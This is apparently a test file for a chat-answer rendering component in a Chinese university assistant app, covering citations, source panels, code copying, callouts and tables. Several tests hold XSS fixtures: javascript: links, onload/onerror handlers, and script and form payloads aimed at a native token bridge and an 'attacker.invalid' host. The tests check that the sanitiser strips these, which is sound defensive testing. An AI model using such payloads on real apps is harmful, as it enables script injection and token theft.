import { act, render, screen, waitFor, within } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { RenderedAnswer } from "./RenderedAnswer";

const readableSource = {
  source_id: "local-1", title: "学生证办理", display_url: null, published_at: null,
  fetched_at: null, level: "local_curated", validity: "active", citation: 1,
  excerpt: "学生证遗失后，应提交补办申请。", excerpt_kind: "local_chunk" as const,
};

test("a valid citation opens the single evidence disclosure and focuses its real source", async () => {
  render(<RenderedAnswer content="请提交补办申请[1]，未知编号[9]。" sources={[readableSource]} />);
  const disclosure = screen.getByRole("button", { name: /查询过程与来源/ });
  expect(disclosure).toHaveAttribute("aria-expanded", "false");
  expect(screen.queryByText(readableSource.excerpt)).not.toBeInTheDocument();
  expect(screen.queryByRole("button", { name: "查看来源 9" })).not.toBeInTheDocument();
  await userEvent.click(screen.getByRole("button", { name: "查看来源 1" }));
  expect(disclosure).toHaveAttribute("aria-expanded", "true");
  expect(screen.getByText(readableSource.excerpt)).toBeInTheDocument();
  expect(document.activeElement).toHaveTextContent("学生证办理");
  expect(screen.queryByRole("link", { name: /查看原文/ })).not.toBeInTheDocument();
});

test("citation preview shows the matching source on focus or hover and can be dismissed", async () => {
  const user = userEvent.setup();
  const source = { ...readableSource, institution: "教务处", level: "official_primary" };
  render(<RenderedAnswer content="提交申请[1]。" sources={[source]} />);
  const marker = screen.getByRole("button", { name: "查看来源 1" });
  await user.tab();
  expect(marker).toHaveFocus();
  const preview = await screen.findByRole("tooltip");
  for (const text of [source.title, source.institution, "官方一手", source.excerpt]) {
    expect(preview).toHaveTextContent(text);
  }
  await user.keyboard("{Escape}");
  expect(screen.queryByRole("tooltip")).not.toBeInTheDocument();
  expect(screen.getByRole("button", { name: /查询过程与来源/ })).toHaveAttribute("aria-expanded", "false");
  await user.hover(marker);
  expect(await screen.findByRole("tooltip")).toHaveTextContent(source.title);
});

test("each adjacent citation opens and focuses its own source", async () => {
  const user = userEvent.setup();
  const secondSource = { ...readableSource, citation: 2, source_id: "local-2", title: "补办申请表" };
  render(<RenderedAnswer content="详情见[1][2]。" sources={[readableSource, secondSource]} />);
  for (const source of [secondSource, readableSource]) {
    const marker = screen.getByRole("button", { name: `查看来源 ${source.citation}` });
    await user.pointer([{ keys: "[TouchA>]", target: marker }, { keys: "[/TouchA]" }]);
    expect(document.activeElement).toHaveTextContent(source.title);
  }
});

test("citations leave code, links, and ambiguous source numbers alone, including unfinished fences", () => {
  const sources = [readableSource, { ...readableSource, citation: 2, source_id: "second" }, { ...readableSource, citation: 2, source_id: "third" }];
  const { container } = render(<RenderedAnswer content={'[1] [2] `[1]` [链接[1]](https://example.edu)\n\n~~~js\nconst a = "[1]"'} sources={sources} />);
  expect(screen.getAllByRole("button", { name: /查看来源/ })).toHaveLength(1);
  expect(screen.getByRole("link", { name: "链接[1]" })).toBeInTheDocument();
  expect(container.querySelector("pre code")).toHaveTextContent('const a = "[1]"');
  expect(container.querySelector("p > code")).toHaveTextContent("[1]");
  expect(screen.queryByRole("button", { name: "查看来源 2" })).not.toBeInTheDocument();
});

test("code copies its displayed contents including indentation, and inline code gets no toolbar", async () => {
  const user = userEvent.setup();
  const write = vi.spyOn(navigator.clipboard, "writeText");
  const { container } = render(<RenderedAnswer content={'`inline`\n\n```python\nif True:\n    print("<ok>")\n```\n\n```\ntext\n```'} sources={[]} />);
  expect(screen.getByText("python")).toBeInTheDocument();
  expect(screen.getByText("纯文本")).toBeInTheDocument();
  const [copy] = screen.getAllByRole("button", { name: "复制代码" });
  expect(screen.getAllByRole("button", { name: "复制代码" })).toHaveLength(2);
  await user.click(copy);
  expect(write).toHaveBeenCalledWith('if True:\n    print("<ok>")\n');
  expect(copy).toHaveTextContent("已复制");
  expect(container.querySelector('[role="status"]')).toHaveTextContent("已复制");
  write.mockRestore();
});

test("a denied clipboard reports a retryable failure", async () => {
  const user = userEvent.setup();
  const write = vi.spyOn(navigator.clipboard, "writeText").mockRejectedValueOnce(new Error("denied"));
  render(<RenderedAnswer content={'```\ntext\n```'} sources={[]} />);
  const copy = screen.getByRole("button", { name: "复制代码" });
  await user.click(copy);
  expect(screen.getByRole("status")).toHaveTextContent("复制失败");
  await user.click(copy);
  expect(screen.getByRole("status")).toHaveTextContent("已复制");
  write.mockRestore();
});

test("old source records are honest, unsafe links are inert and cache markers are not evidence", async () => {
  render(<RenderedAnswer content="参考回答。" sources={[
    { ...readableSource, excerpt: undefined, display_url: "javascript:alert(1)" },
    { ...readableSource, source_id: "semantic-cache", title: "语义缓存回答", citation: "缓存" },
  ]} limitations={["此资料可能过期。"]} />);
  const disclosure = screen.getByRole("button", { name: /查询过程与来源.*1/ });
  disclosure.focus();
  await userEvent.keyboard("{Enter}");
  expect(screen.getByText("此回答未保留原文片段。")).toBeInTheDocument();
  expect(screen.queryByText("语义缓存回答")).not.toBeInTheDocument();
  expect(screen.queryByRole("link")).not.toBeInTheDocument();
  expect(screen.getByText("此资料可能过期。")).toBeInTheDocument();
});

test("answer-wide metadata never claims fact-by-fact verification or repeats the whole answer", async () => {
  render(<RenderedAnswer content="这是完整回答。" sources={[readableSource]} claims={[{
    claim_id: "c1", text: "这是完整回答。", kind: "factual", status: "confirmed",
    verification_scope: "answer", evidence: [{ source_id: "local-1", evidence_type: "local", relation: "supports", excerpt_hash: "hash", citation: 1 }],
  }]} stages={["local_retrieval", "completed"]} />);
  await userEvent.click(screen.getByRole("button", { name: /查询过程与来源/ }));
  expect(screen.getAllByText("这是完整回答。")).toHaveLength(1);
  expect(screen.queryByText("已核实")).not.toBeInTheDocument();
  expect(screen.queryByText(/逐条核查/)).not.toBeInTheDocument();
  expect(screen.getByText("本地资料检索")).toBeInTheDocument();
});

test("github alerts syntax becomes a semantic callout with data attributes", () => {
  const content = "正文。\n\n> [!WARNING]\n> 教务接口不可用，以下为本地缓存。\n\n结束。";
  const { container } = render(<RenderedAnswer content={content} sources={[]} />);

  const callout = container.querySelector("blockquote.callout");
  expect(callout).not.toBeNull();
  expect(callout?.getAttribute("data-callout")).toBe("WARNING");
  expect(callout?.className).toContain("callout--warning");
  expect(screen.getByText(/教务接口不可用/)).toBeInTheDocument();
  // 标记本身必须被剥离，不能残留给用户看
  expect(container.textContent).not.toContain("[!WARNING]");
});

test("callout keeps inline markdown and does not swallow the block", () => {
  const content = "> [!NOTE]\n> **样本量过少**，仅供参考。\n> 第二行。";
  const { container } = render(<RenderedAnswer content={content} sources={[]} />);

  expect(container.querySelector("blockquote.callout strong")?.textContent).toBe("样本量过少");
  expect(container.textContent).toContain("第二行。");
});

test("plain blockquotes stay plain (review quotes are not turned into callouts)", () => {
  const { container } = render(<RenderedAnswer content={'> “老师讲得很好”——某同学(2025秋)'} sources={[]} />);

  expect(container.querySelector("blockquote.callout")).toBeNull();
  expect(container.querySelector("blockquote")).not.toBeNull();
});

test("unknown alert kind is left untouched", () => {
  const content = "> [!BOGUS]\n> 不应被当成提示块";
  const { container } = render(<RenderedAnswer content={content} sources={[]} />);

  expect(container.querySelector("blockquote.callout")).toBeNull();
  expect(container.textContent).toContain("[!BOGUS]");
});

test("citation pills still render inside a callout body", () => {
  const content = "> [!IMPORTANT]\n> 该操作需在官方系统完成[1]。";
  const { container } = render(
    <RenderedAnswer
      content={content}
      sources={[{
        source_id: "s1", title: "教务处", display_url: "https://www.teach.ustc.edu.cn/",
        institution: "中国科学技术大学教务处", domain: "www.teach.ustc.edu.cn",
        published_at: null, fetched_at: "2026-09-15T00:00:00Z", level: "official_primary",
        validity: "valid", citation: 1,
      }]}
    />,
  );

  expect(container.querySelector("blockquote.callout sup.cite")).not.toBeNull();
});

test("untrusted answer HTML cannot embed documents or inject native-bridge script", () => {
  const content = `<iframe srcdoc="<script>window.Capacitor</script>"></iframe>
<form action="https://attacker.invalid"><input name="token"><button>submit</button></form>
<object data="data:text/html,evil"></object><embed src="https://attacker.invalid">
<script>window.Capacitor.Plugins.SecureToken.get()</script><svg onload="alert(1)"></svg>
<p onclick="alert(1)" style="position:fixed" class="app-shell">仍可阅读的正文</p>`;
  const { container } = render(<RenderedAnswer content={content} sources={[]} />);
  expect(container.querySelector("iframe,form,input,button,object,embed,script,svg")).toBeNull();
  expect(container.querySelector("[onclick],[onload],[style]")).toBeNull();
  expect(container.querySelector(".app-shell")).toBeNull();
  expect(screen.getByText("仍可阅读的正文")).toBeInTheDocument();
});

test("sanitized answers keep GFM tables and safe links while rejecting executable URL schemes", () => {
  const content = `| 课程 | 学分 |\n| --- | --- |\n| 测试课程 | 2 |\n\n
<a href="javascript:alert(1)">unsafe</a><a href="data:text/html,evil">data</a>
<a href="file:///private/token">file</a><a href="https://jw.ustc.edu.cn/">教务</a>`;
  const { container } = render(<RenderedAnswer content={content} sources={[]} />);
  expect(container.querySelector("table td")?.textContent).toBe("测试课程");
  expect(screen.getByRole("link", { name: "教务" }).getAttribute("href")).toBe("https://jw.ustc.edu.cn/");
  expect(screen.getByRole("link", { name: "教务" })).toHaveClass("answer-link");
  expect(screen.getByRole("link", { name: "教务" })).toHaveAttribute("target", "_blank");
  expect(screen.getByRole("link", { name: "教务" })).toHaveAttribute("rel", "noopener noreferrer");
  expect([...container.querySelectorAll("a[href]")].map((node) => node.getAttribute("href"))).toEqual(["https://jw.ustc.edu.cn/"]);
});

const courseTable = `| 课程 | 学分 |
| --- | --- |
| **图论** | 3 |
| 数据结构 | 4 |
| [组合数学](https://example.edu/course) | 2 |`;

test("long answer tables show only two previews and expose every original row on demand", async () => {
  const user = userEvent.setup();
  render(<RenderedAnswer content={courseTable} sources={[]} />);

  expect(screen.queryByRole("table")).not.toBeInTheDocument();
  expect(screen.getByText("图论")).toBeInTheDocument();
  expect(screen.getByText("数据结构")).toBeInTheDocument();
  expect(screen.queryByText("组合数学")).not.toBeInTheDocument();
  await user.click(screen.getByRole("button", { name: "查看表格（3 行）" }));

  const detail = within(screen.getByRole("dialog"));
  expect(detail.getByRole("table").querySelectorAll("tbody tr")).toHaveLength(3);
  expect(detail.getByText("图论").tagName).toBe("STRONG");
  expect(detail.getByRole("link", { name: "组合数学" })).toHaveAttribute("href", "https://example.edu/course");
});

test("wide or verbose tables are compact even when there is only one row", () => {
  const { rerender } = render(<RenderedAnswer content={
    "| 课程 | 教师 | 学分 | 时间 |\n| --- | --- | --- | --- |\n| 图论 | 张老师 | 3 | 周一 |"
  } sources={[]} />);
  expect(screen.queryByRole("table")).not.toBeInTheDocument();
  expect(screen.getByRole("button", { name: "查看表格（1 行）" })).toBeInTheDocument();

  rerender(<RenderedAnswer content={
    `| 课程 | 说明 |\n| --- | --- |\n| 图论 | ${"课程说明很长，需要在详情中查看。".repeat(12)} |`
  } sources={[]} />);
  expect(screen.queryByRole("table")).not.toBeInTheDocument();
  expect(screen.getByRole("button", { name: "查看表格（1 行）" })).toBeInTheDocument();
});

test("small short tables remain directly readable", () => {
  render(<RenderedAnswer content={"| 项目 | 数量 |\n| --- | --- |\n| 必修 | 2 |\n| 选修 | 3 |"} sources={[]} />);
  expect(screen.getByRole("table").querySelectorAll("tbody tr")).toHaveLength(2);
  expect(screen.queryByRole("button", { name: /查看表格/ })).not.toBeInTheDocument();
});

test("closing full answer details restores focus to its opener", async () => {
  const user = userEvent.setup();
  render(<RenderedAnswer content={courseTable} sources={[]} />);
  const opener = screen.getByRole("button", { name: "查看表格（3 行）" });
  await user.click(opener);
  expect(screen.getByRole("dialog")).toBeInTheDocument();
  await user.keyboard("{Escape}");
  await waitFor(() => expect(screen.queryByRole("dialog")).not.toBeInTheDocument());
  expect(opener).toHaveFocus();
});

test("following a citation inside table details closes the sheet and transfers focus to its source", async () => {
  const user = userEvent.setup();
  render(<RenderedAnswer content={`${courseTable}\n| 离散数学[1] | 4 |`} sources={[readableSource]} />);
  const opener = screen.getByRole("button", { name: "查看表格（4 行）" });
  await user.click(opener);
  const marker = within(screen.getByRole("dialog")).getByRole("button", { name: "查看来源 1" });
  act(() => marker.focus());
  await user.keyboard("{Enter}");
  await waitFor(() => expect(screen.queryByRole("dialog")).not.toBeInTheDocument());
  await waitFor(() => expect(screen.getByText(readableSource.excerpt).closest(".source-item")).toHaveFocus());
  expect(screen.getByRole("button", { name: /查询过程与来源/ })).toHaveAttribute("aria-expanded", "true");
  await user.click(opener);
  await user.keyboard("{Escape}");
  await waitFor(() => expect(opener).toHaveFocus());
});

test("streaming table growth preserves the open detail and updates its complete rows", async () => {
  const user = userEvent.setup();
  const { rerender } = render(<RenderedAnswer content={courseTable} sources={[]} />);
  await user.click(screen.getByRole("button", { name: "查看表格（3 行）" }));

  rerender(<RenderedAnswer content={`${courseTable}\n| 数学分析 | 5 |`} sources={[]} />);

  const detail = within(screen.getByRole("dialog"));
  expect(detail.getByRole("table").querySelectorAll("tbody tr")).toHaveLength(4);
  expect(detail.getByText("数学分析")).toBeInTheDocument();
});

test("raw HTML in collapsed table details retains the answer sanitizer", async () => {
  const user = userEvent.setup();
  const content = `| 课程 | 说明 |
| --- | --- |
| 图论 | <a href="javascript:alert(1)">不能执行</a> |
| 代数 | <strong>原有格式</strong> |
| 分析 | <img src="https://example.edu/icon.png" onerror="alert(1)"><script>evil()</script> |`;
  render(<RenderedAnswer content={content} sources={[]} />);
  await user.click(screen.getByRole("button", { name: "查看表格（3 行）" }));
  const dialog = screen.getByRole("dialog");
  expect(dialog.querySelector("script,[onerror],[href^='javascript:']")).toBeNull();
  expect(within(dialog).getByText("原有格式").tagName).toBe("STRONG");
  expect(dialog.querySelector("img")).toHaveAttribute("src", "https://example.edu/icon.png");
});
